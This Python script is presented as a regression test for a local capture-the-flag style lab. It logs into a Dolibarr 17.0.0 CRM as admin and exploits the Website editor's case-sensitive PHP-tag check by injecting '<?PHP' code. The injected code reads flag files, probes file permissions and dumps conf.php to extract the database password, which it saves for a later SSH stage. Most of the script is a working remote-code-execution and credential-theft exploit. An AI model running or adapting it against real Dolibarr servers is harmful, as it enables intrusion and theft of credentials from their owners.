#!/usr/bin/env python3
"""HTTP-only Dolibarr 17.0.0 Website editor integration regression.

Operates on a disposable, locally hosted test target. Uses the real CRM login,
website creation, page creation and source-edit actions. No simulated endpoints.
"""
import os
import re
import subprocess
from html.parser import HTMLParser
from http.cookiejar import CookieJar
from urllib.parse import urlencode, urljoin
from urllib.request import HTTPCookieProcessor, Request, build_opener

BASE = os.environ.get("BOARDLIGHT_BASE", "http://crm.boardlight.trytopwn.test:18080").rstrip("/") + "/"
STAGE = os.environ.get("BOARDLIGHT_STAGE", "full").lower()
if STAGE not in {"web", "full"}:
    raise SystemExit("BOARDLIGHT_STAGE must be web or full")
opener = build_opener(HTTPCookieProcessor(CookieJar()))


class LoginForm(HTMLParser):
    def __init__(self):
        super().__init__()
        self.active = False
        self.action = None
        self.fields = {}

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "form" and attrs.get("id") == "login":
            self.active = True
            self.action = attrs.get("action", "")
        if self.active and tag == "input" and attrs.get("name"):
            self.fields[attrs["name"]] = attrs.get("value", "")

    def handle_endtag(self, tag):
        if tag == "form":
            self.active = False


def get(route):
    with opener.open(urljoin(BASE, route), timeout=30) as response:
        return response.read().decode("utf-8", "replace")


def post(route, values):
    with opener.open(
        Request(urljoin(BASE, route), data=urlencode(values).encode("utf-8")),
        timeout=45,
    ) as response:
        return response.read().decode("utf-8", "replace")


def csrf(route):
    html = get(route)
    match = re.search(r'<input\s+[^>]*name="token"[^>]*value="([^"]+)"', html, re.I)
    if not match:
        raise AssertionError(f"Missing native Dolibarr CSRF form token on {route}")
    return match.group(1)


def sql(query):
    result = subprocess.check_output(
        ["docker", "exec", "boardlight-ci", "mysql", "-N", "-uroot", "-e", query],
        text=True,
        timeout=20,
    )
    return result.strip()


login = LoginForm()
login.feed(get(""))
assert login.action is not None and login.fields.get("token"), "CRM login form missing"
login.fields.update(username="admin", password=os.environ.get("ADMIN_PASSWORD", "admin"))
post(login.action, login.fields)
homepage = get("website/index.php")
assert "Website" in homepage or "Websites" in homepage, "Native Website module inaccessible"

# The same original Website controls used by a normal CMS administrator.
ref = "ci_training_site"
token = csrf("website/index.php?action=createsite")
post("website/index.php", {
    "token": token,
    "action": "addsite",
    "WEBSITE_REF": ref,
    "WEBSITE_LANG": "en",
    "WEBSITE_DESCRIPTION": "Editorial test site",
})
site_id = sql("SELECT rowid FROM dolibarr.llx_website WHERE ref='ci_training_site' LIMIT 1")
assert site_id.isdigit(), "Original Website create action did not persist the site"

page_url = "validation"
token = csrf("website/index.php?website=" + ref + "&action=createcontainer")
post("website/index.php", {
    "token": token,
    "action": "addcontainer",
    "website": ref,
    "WEBSITE_TITLE": "Validation of CMS editor",
    "WEBSITE_PAGENAME": page_url,
    "WEBSITE_TYPE_CONTAINER": "page",
    "WEBSITE_LANG": "en",
    "sample": "empty",
})
page_id = sql(
    "SELECT rowid FROM dolibarr.llx_website_page "
    "WHERE fk_website=" + site_id +
    " AND pageurl='validation' LIMIT 1"
)
assert page_id.isdigit(), "Original Website page creation did not persist"

edit = f"website/index.php?website={ref}&pageid={page_id}&action=editsource"
form_token = csrf(edit)
# Ordinary non-script page edit must work as well.
post("website/index.php", {
    "token": form_token,
    "action": "updatesource",
    "website": ref,
    "pageid": page_id,
    "PAGE_CONTENT": "<main><h1>Normal content editor works</h1></main>",
})
normal = get(f"public/website/index.php?website={ref}&pageid={page_id}")
assert "Normal content editor works" in normal, "Native Website renderer broken"
print("PASS: Native Dolibarr create/edit/publish normal page")

# The vulnerable original editor should refuse lower-case PHP, but its
# case-sensitive check fails to recognize the mixed-case PHP opening tag.
token = csrf(edit)
post("website/index.php", {
    "token": token,
    "action": "updatesource",
    "website": ref,
    "pageid": page_id,
    "PAGE_CONTENT": '<?php echo "SHOULD_NOT_EXECUTE"; ?>',
})
blocked = get(f"public/website/index.php?website={ref}&pageid={page_id}")
assert "SHOULD_NOT_EXECUTE" not in blocked, "Lower-case PHP restriction is missing"
print("PASS: Normal lower-case script is rejected by upstream guard")

token = csrf(edit)
post("website/index.php", {
    "token": token,
    "action": "updatesource",
    "website": ref,
    "pageid": page_id,
    "PAGE_CONTENT": '<?PHP echo trim(file_get_contents("/var/lib/boardlight/web.txt")); ?>',
})
rendered = get(f"public/website/index.php?website={ref}&pageid={page_id}")
expected = open("labs/boardlight/flags/web.txt", encoding="utf-8").read().strip()
assert expected in rendered, "Native PHP page did not execute under Web file permissions"
print("PASS: Genuine vulnerable PHP editor produced exact Web Flag over HTTP")
token = csrf(edit)
post("website/index.php", {
    "token": token,
    "action": "updatesource",
    "website": ref,
    "pageid": page_id,
    "PAGE_CONTENT": '<?PHP echo (is_readable("/home/larissa/user.txt") ? "USER_READABLE" : "USER_DENIED")."|".(is_readable("/root/root.txt") ? "ROOT_READABLE" : "ROOT_DENIED"); ?>',
})
permissions_page = get(f"public/website/index.php?website={ref}&pageid={page_id}")
assert "USER_DENIED|ROOT_DENIED" in permissions_page, "www-data unexpectedly reads a later-stage Flag"
print("PASS: www-data cannot read the larissa User Flag or Root Flag")
if STAGE == "web":
    print("PASS: Web-only Challenge stopped after the www-data Web Flag; no application credentials were extracted")
    raise SystemExit(0)

# Continue the same real Web foothold: disclose the application's own
# database credential through the vulnerable CMS page, not docker exec.
token = csrf(edit)
post("website/index.php", {
    "token": token,
    "action": "updatesource",
    "website": ref,
    "pageid": page_id,
    "PAGE_CONTENT": '<?PHP echo file_get_contents("/var/www/html/conf/conf.php"); ?>',
})
config_page = get(f"public/website/index.php?website={ref}&pageid={page_id}")
match = re.search(r"dolibarr_main_db_pass\s*=\s*'([^']+)'", config_page)
assert match, "Web foothold could not recover the real Dolibarr database password"
password = match.group(1)
output = os.environ.get("BOARDLIGHT_CREDENTIAL_OUTPUT", "/tmp/boardlight-ssh-password")
with open(output, "w", encoding="utf-8") as handle:
    handle.write(password + chr(10))
os.chmod(output, 0o600)
print("PASS: Same native Web RCE disclosed the real application credential for the SSH stage")

